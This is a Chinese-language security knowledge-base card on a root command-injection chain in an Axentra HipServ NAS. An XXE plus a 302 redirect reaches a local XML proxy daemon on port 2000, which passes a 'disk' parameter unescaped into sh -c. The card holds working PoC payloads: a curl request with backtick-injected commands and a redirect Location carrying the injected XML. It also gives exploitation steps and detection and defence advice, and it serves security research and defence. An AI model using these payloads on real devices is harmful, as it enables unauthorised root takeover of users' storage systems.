---
id: web-generic-ssrf-local-xml-command-proxy-daemon-param-backtick-root-rce
title: SSRF/XXE 打本机 127.0.0.1:2000 的 XML 命令代理守护进程：proxy_request 的 command_name/operation_name/parameter(disk) 被拼进 /bin/sh -c 脚本，disk 里反引号命令注入 → root RCE（守护进程 strstr 找 <?xml 容忍请求前缀）
type: scenario
domain: web
path: web/generic/ssrf
technique: local-xml-command-proxy-daemon-param-backtick-injection-root
tags:
- ssrf
- xxe
- command-injection
- xml
- daemon
- localhost
- root
- rce
- nas
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:51:38+08:00'
  notes: 已对照原文核对（systemProxyRequest XML 格式、sub_A810 strstr、strace execve 链、反引号注入与 root 写文件）；未实测
url: /docs/web/generic/ssrf/web-generic-ssrf-local-xml-command-proxy-daemon-param-backtick-root-rce/
draft: false
kb_aliases:
- oe-spd
- systemProxyRequest
- AxServerProxy
- proxy_request
- 127.0.0.1:2000
- XML 命令代理守护进程
- disk 参数 命令注入
- 反引号 注入 守护进程
- /usr/lib/spd/scripts/usb/usbremoveall
- 本机守护进程 root 命令注入
---

## 一句话结论

Axentra HipServ 的 PHP 侧 `classes/AxServerProxy.php::systemProxyRequest()` 用 `fsockopen('127.0.0.1', 2000)` 把 `<proxy_request><command_name>…</command_name><operation_name>…</operation_name><parameter parameter_name="disk">…</parameter></proxy_request>` 发给本地二进制守护进程（`/sbin/oe-spd`）；守护进程按 command/operation 调 `/usr/lib/spd/` 下的程序与 shell 脚本，把 disk 参数原样拼进 `sh -c "/usr/lib/spd/scripts/usb/usbremoveall /dev/<disk> manual"` 等命令 → `disk=dev_`id>/tmp/pwned`` 反引号命令注入，守护进程以 root 运行 → root RCE。守护进程用 `strstr` 在收到的数据里找 `<?xml version="1.0"?>` 才开始解析，所以 HTTP 请求行/查询串里的 XML 也能被接受——配合 XXE + 302 Location 把载荷塞进 `http://127.0.0.1:2000/a.php?d=<XML>` 的 URL 即可从外部打穿。

## 原理

- **内部 XML 命令代理**：PHP `AxServerProxy.php` 的 `systemProxyRequest($command, $operation, $params = array(), $reqData = '')` 连 `127.0.0.1:2000`，构造 XML：根 `proxy_request`，子节点 `command_name`、`operation_name`、`<parameter parameter_name="...">值</parameter>`（以及可选嵌套 reqData），`fputs($fp, $doc->saveXML())` 后读回 `proxy_return`。
- **守护进程侧**：`/sbin/oe-spd` 的 `sub_A810` 处理 socket 数据，先 `v10 = strstr(*v3, "<?xml version=\"1.0\"?>")`——用 strstr 跳过前面的垃圾数据直到 XML 开头（因此 HTTP 请求行、查询串、伪装路径都不影响解析）；随后按 `command_name`/`operation_name` 分发到 `/usr/lib/spd/` 的程序与 `/usr/lib/spd/scripts/` 脚本。
- **命令注入**：以 `usb`/`eject` 为例，strace 显示 daemon 依次 `execve("/usr/lib/spd/usb", ...)`、`execve("/bin/sh", ["sh","-c","/usr/lib/spd/scripts/usb/usbremoveall /dev/BOGUS_DEVICE manual"])`、`execve("/bin/sh", ["sh","-c","grep /dev/BOGUS_DEVICE /etc/mtab"])`；`disk` 参数值由 XML 指定、未经转义就进 `sh -c`，反引号 `\`echo pwnEd\`` 即被 shell 展开执行（strace 中变成 `/dev/`echo pwnEd``）。
- **以 root 运行**：daemon 进程 uid=0；写文件验证 `disk=dev_\`id>/tmp/pwned\``（或 `a\`id>/var/www/html/html/pwned.txt\``），`curl http://axentra.local/pwned.txt` 返回 `uid=0(root) gid=0(root)`。
- **从 Web 触达 127.0.0.1:2000**：本地端口外部不可达，原文用 XXE（未授权 REST XML 聚合接口）+ 外部实体 SYSTEM 指向攻击者 302 脚本，`Location: http://127.0.0.1:2000/a.php?d=<?xml version="1.0"?><proxy_request>...</proxy_request>`，让 libxml HTTP 客户端跟随重定向把载荷随 URL 发到 2000 端口；daemon 的 strstr 忽略前缀，直接在查询串里认出 `<?xml` 并解析。
- **边界**：直接写在 XXE SYSTEM URI 里的载荷会被判非法 URL，需 302 Location 绕过（见关联卡）；本地验证可直接 `curl -vd '<xml>' http://127.0.0.1:2000/`。

## 触发条件

- Web 主机存在仅监听/可访问的本机 XML 命令代理服务（此处 127.0.0.1:2000），其 XML 字段（command、operation、parameter）映射到 shell 脚本或命令行拼接。
- 参数值未经 shell 转义/白名单（如设备名直接拼 `/dev/<disk>`）。
- 守护进程以 root 等高权限运行。
- 攻击者能通过 SSRF/XXE（或其他内网请求原语）让请求到达该端口，且数据可放在请求任意位置（查询串/body，解析器 strstr 容忍前缀）；或能直达该端口。

## 利用步骤

1. 读源码/固件：PHP `AxServerProxy.php` 的 `systemProxyRequest` 给出 XML 消息格式与 127.0.0.1:2000；反编译 `/sbin/oe-spd` 或看 `/usr/lib/spd/scripts/` 得出 command/operation/parameter 名。
2. 本地/本机发一条合法 XML：`<proxy_request><command_name>usb</command_name><operation_name>eject</operation_name><parameter parameter_name="disk">BOGUS_DEVICE</parameter></proxy_request>`，`strace -f -s 10000000 -q -e execve -p <pid>` 看 `execve("/bin/sh", ["sh","-c","... usbremoveall /dev/BOGUS_DEVICE manual" ...])` 确认拼接。
3. 注入测试：`disk=dev_\`echo pwnEd\`` → strace 中命令被展开；写文件验证 `disk=dev_\`id>/tmp/pwned\`` 或 `a\`id>/var/www/html/html/pwned.txt\``。
4. 从外部复现：利用未授权 XML 接口 XXE，实体 SYSTEM 指向攻击者的 302 脚本（Location 指 127.0.0.1:2000 并带含上述 XML 的查询串），libxml 跟随重定向送达。
5. `curl http://<target>/pwned.txt` 验证 `uid=0(root)`；可进一步反弹 root shell。

## PoC

```text
# 本地验证（原文 curl）
curl -vd '<?xml version="1.0"?><proxy_request><command_name>usb</command_name><operation_name>eject</operation_name><parameter parameter_name="disk">dev_`id>/tmp/pwned`</parameter></proxy_request>' http://127.0.0.1:2000/
```

```text
# strace 观察到的 daemon 行为（节选）
execve("/usr/lib/spd/usb", ["/usr/lib/spd/usb"], ...)
execve("/bin/sh", ["sh", "-c", "/usr/lib/spd/scripts/usb/usbremoveall /dev/BOGUS_DEVICE manual"], ...)
execve("/bin/sh", ["sh", "-c", "grep /dev/BOGUS_DEVICE /etc/mtab"], ...)
```

```text
# 从 Web 触达：攻击者 302 脚本的 Location（详见 302 重定向卡）
Location: http://127.0.0.1:2000/a.php?d=<?xml version="1.0"?><proxy_request><command_name>usb</command_name><operation_name>eject</operation_name><parameter parameter_name="disk">a`id>/var/www/html/html/pwned.txt`</parameter></proxy_request>
```

## 变体与关联

- 关联：[[web-generic-xxe-system-uri-invalid-302-location-payload-redirect]]（把 XML 载荷送进 127.0.0.1:2000 的 302 技巧）、[[web-generic-xxe-rest-aggregator-loadxml-libxml-old-external-entity-ssrf]]（本链入口 XXE）、[[web-generic-ssrf-gopher-grpc-cleartext-checkhealth-command-injection]]、[[web-generic-ssrf-apache-cgi-content-type-proxy-localhost-bypass-cmd-injection]]、[[web-generic-ssrf-gopher-post-internal-post-endpoint]]（内网 POST 端点用 gopher 构造）。
- 变体：若解析器不 strstr 而严格要求 body 为 XML 且只收 POST，可改用 gopher/302-307 保留方法（见 ssrf 重定向方法语义卡）；注入字符可为反引号、`$()`、`;`、管道，视脚本引用方式；同样思路可用于其它硬件 NAS/路由器的本机 root 辅助守护进程。
- 边界：需要该内部服务存在且参数可控；若参数被引号包裹需闭合引号；若守护进程降权/需鉴权则危害降低；从外部需先有 SSRF/XXE 才能到达 127.0.0.1。

## 检测与防御

- 审计：本地管理/RPC 守护进程把 XML 字段映射到 `system()`/`sh -c` 的代码（本卡 grep `systemProxyRequest`、`proxy_request`、`/usr/lib/spd/scripts/`）；检查参数是否白名单/转义。
- 防御：用 execve 数组参数（不经 shell）或严格转义；参数白名单（设备名正则）；守护进程降权到专用用户并加鉴权/签名；限制 Web 进程访问 127.0.0.1 管理端口与出站。
- 检测：HTTP 请求 URL/查询串中出现 `<?xml`、`<proxy_request>`、`command_name`；SSRF 到 127.0.0.1:2000 的请求；守护进程日志中参数含反引号/`$(`/分号；Webroot 出现 `pwned.txt` 类新文件。
